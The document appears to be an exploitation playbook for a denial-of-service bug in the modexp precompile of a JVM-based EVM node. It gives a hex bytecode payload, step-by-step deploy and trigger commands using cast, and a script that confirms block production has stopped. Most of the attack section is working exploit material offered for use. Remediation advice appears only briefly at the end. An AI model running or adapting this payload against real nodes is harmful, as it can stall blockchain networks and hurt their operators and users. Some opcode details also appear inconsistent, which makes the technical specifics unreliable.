# EVM modexp Precompile DoS via Computational Explosion

## Overview

EVM modexp precompile (address `0x05`) accepts attacker-controlled inputs for big-integer modular exponentiation. Bug in gas metering or input validation allows inputs where actual computation far exceeds charged gas, stalling block processing for 8+ minutes. Single transaction containing crafted smart contract sufficient to halt all block production on affected node.

## Indicators of Vulnerability

- Node uses JVM-based EVM implementation (Java/Kotlin) where modexp is backed by native BigInteger
- EIP-198 gas cost formula implemented but computation time diverges for extreme inputs
- Node exhibits `java.lang.OutOfMemoryError` or excessive GC when processing blocks with modexp calls
- Large gap between wall-clock and CPU user time during modexp (indicates memory/GC overhead, not pure computation)
- No timeout or max input-size enforcement on precompile execution

## Exploitation Methodology

1. **Identify node implementation** — confirm EVM-compatible, modexp at `0x05`; check if JVM-based
2. **Construct EVM bytecode** — use `DUP`, `SWAP`, `PUSH` to build modexp inputs triggering worst-case computation; issue `STATICCALL` to `0x05`
3. **Verify gas arithmetic** — calculate EIP-198 gas cost to confirm accepted by network (within block gas limit) while real execution is orders of magnitude longer
4. **Deploy contract** — submit deployment transaction with crafted bytecode from any funded address
5. **Trigger execution** — call deployed contract; any node processing this transaction enters long-running path
6. **Observe stall** — monitor block production; affected nodes cease processing for 8+ minutes

## Example Requests and Responses

### Crafted EVM Bytecode Payload

```
# Hex-encoded EVM bytecode invoking modexp (0x05) via STATICCALL with worst-case inputs
3332335b59313660d53d601c30303030333333333d601c30303030333333333333321b1b1b1b325b593136
605858425a606052015952601d52609880808060006000600536f1603d3333321b1b1b1b32365b315960
5858425a606052015952601d52609880808060006000600536f1603d313880813b60003960006000f50a
30303030303030
```

Key opcodes:
- `0x36` (`CALLDATASIZE`) — loop construction
- `0xf1` / `0xf4` — `CALL` / `DELEGATECALL` to `0x05`
- `0x3b` (`EXTCODESIZE`) — stack priming
- `0x0a` — `EXP` opcode, computational load before precompile call

### JVM Unit Test Execution

```bash
# Default 3 GB heap — OOM before computation completes
java -Xmx3G -cp rskj-core.jar org.ethereum.vm.ModexpDosTest

# 10 GB heap — observe wall-clock time (~8 min 23 sec)
java -Xmx10G -cp rskj-core.jar org.ethereum.vm.ModexpDosTest
```

### Execution Timing (confirmed run)

```
# Massive gap between real and user time = JVM in GC, not arithmetic
real    8m23.429s
user    0m3.147s
sys     0m0.265s
```

### EIP-198 Gas Cost Formula

```
gas_cost = max(200, floor(adjusted_exponent_length * max(Bsize, Msize)^2 / GQUADDIVISOR))

GQUADDIVISOR = 20 (constant per EIP-198)
```

Vulnerability: formula underestimates real cost — inputs exist where gas is acceptable but BigInteger allocates GBs of intermediate memory → JVM spends minutes in GC.

## Validation and Impact Demonstration

**CONFIRM**

```bash
# Deploy crafted contract (no special privileges; any funded account)
cast send --rpc-url http://127.0.0.1:4444 \
  --private-key <funded_key> \
  --create \
  0x3332335b59313660d53d601c30303030333333333d601c...
```

**EXPLOIT**

```bash
# Call deployed contract to trigger modexp payload
cast send --rpc-url http://127.0.0.1:4444 \
  --private-key <funded_key> \
  <deployed_contract_address> ""

# Watch block number freeze
watch -n 1 'cast block-number --rpc-url http://127.0.0.1:4444'
```

**POC**

```bash
BEFORE=$(cast block-number --rpc-url http://127.0.0.1:4444)
# Trigger stall, then wait 10 minutes
sleep 600
AFTER=$(cast block-number --rpc-url http://127.0.0.1:4444)
echo "Blocks produced during stall: $((AFTER - BEFORE))"
# Expected: 0 or 1
```

## Key Takeaways

- Single transaction sufficient to stall entire EVM node 8+ minutes; no authentication needed; only enough gas to cover metered (not real) cost.
- Attack surface extends to all precompiles accepting attacker-controlled inputs: `ecrecover` (0x01), SHA-256 (0x02), RIPEMD-160 (0x03), identity (0x04), bn256 pairing (0x08), blake2f (0x09).
- JVM implementations disproportionately vulnerable: large BigInteger intermediate allocations trigger GC storms; real cost is memory pressure, not CPU cycles — EIP-198 doesn't model this.
- Diagnostic signature: large real/user time ratio. Wall-clock >> CPU user time → stalling in GC, not computation.
- Remediation: validate modexp inputs against max allowable sizes before execution; enforce precompile execution timeouts; recalibrate gas constants to reflect worst-case memory allocation.
